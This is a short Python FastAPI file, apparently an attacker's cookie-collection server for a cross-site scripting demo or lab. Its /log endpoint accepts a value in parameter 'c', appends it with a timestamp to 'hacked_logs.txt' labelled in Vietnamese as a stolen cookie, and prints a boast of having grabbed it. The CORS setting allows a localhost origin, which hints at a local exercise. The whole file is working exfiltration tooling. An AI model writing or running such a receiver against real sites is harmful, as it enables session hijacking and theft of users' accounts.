from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
import datetime
from pathlib import Path

app = FastAPI()
app.add_middleware(
    CORSMiddleware,
    allow_origins=["http://localhost:3010", "http://127.0.0.1:3010"],
    allow_credentials=False,
    allow_methods=["*"],
    allow_headers=["*"],
)
LOG_FILE = Path(__file__).parent / "hacked_logs.txt"

@app.get("/log")
def log_stolen_data(c: str):
    timestamp = datetime.datetime.now().strftime("%H:%M:%S")
    with LOG_FILE.open("a", encoding="utf-8") as f:
        f.write(f"[{timestamp}] Cookie đánh cắp: {c}\n")
    print(f"🔥 Đã hốt được: {c}")
    return {"status": "Captured"}
